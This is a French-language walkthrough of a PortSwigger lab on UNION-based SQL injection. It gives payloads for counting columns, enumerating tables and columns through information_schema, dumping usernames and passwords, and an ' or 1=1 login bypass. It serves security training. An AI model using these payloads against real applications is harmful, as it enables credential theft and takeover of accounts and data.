---
icon: database
---

# Énumération de bases de données (non-Oracle)

### SQL injection attack, listing the database contents on non-Oracle databases

{% embed url="https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle" %}

#### Contexte

* Paramètre vulnérable : filtre `category` (injection via `WHERE`).
* L’application renvoie les résultats SQL dans la réponse, permettant un `UNION`-based extraction.

#### Objectif

* Identifier le nom de la table contenant les identifiants, découvrir ses colonnes, extraire les paires `username` / `password` et se connecter en tant qu’`administrator`.

#### Méthodología (phases concises)

1.  **Déterminer le nombre de colonnes**\
    Exemple :

    ```sql
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```

    * Incrémenter l’indice jusqu’à provoquer une erreur → connaître le nombre de colonnes pour `UNION`.
2.  **Valider `UNION SELECT`**\
    Exemple (2 colonnes) :

    ```sql
    ' UNION SELECT '1','2'-- -
    ```

    * Adapter aux N colonnes retournées (utiliser `NULL` pour colonnes non pertinentes).
3.  **Énumérer les tables** (bases non-Oracle — `information_schema`)

    ```sql
    ' UNION SELECT NULL, table_name
      FROM information_schema.tables
      WHERE table_schema = 'public'-- -
    ```

    * Permet de lister tables dans le schéma `public` (Postgres/MySQL compatible).
4. Énumérer les colonnes d’une table identifiée

```sql
' UNION SELECT NULL, column_name
  FROM information_schema.columns
  WHERE table_schema = 'public' AND table_name = 'users_arejzy'-- -
```

* Remplacer `users_arejzy` par la table découverte.

5. Extraire le contenu (dump)

Exemple (colonnes identifiées password\_qxbwwb, username\_lidnwi) :

```sql
' UNION SELECT password_qxbwwb, username_lidnwi
  FROM users_arejzy-- -
```

* Ajuster l’ordre/types de colonnes selon la requête vulnérable (utiliser `CAST`/`CONCAT`/`NULL` si besoin).

6. Bypass / login

* Une fois username = administrator et son password récupérés, se connecter via la page d’authentification.
* Alternativement, utiliser un payload d’auth bypass si la table n’est pas directement accessible (ex. username = ' or 1=1-- -), mais l’exfiltration direct est préférable pour preuve.

#### Résultat attendu

* Liste des noms de tables, colonnes, puis dump des credentials.
* Connexion réussie en tant qu’`administrator` en utilisant les identifiants exfiltrés.

#### Impact

* Compromission de comptes (escalade complète si admin), exfiltration d’informations sensibles, modification/suppression de données, extorsion possible.
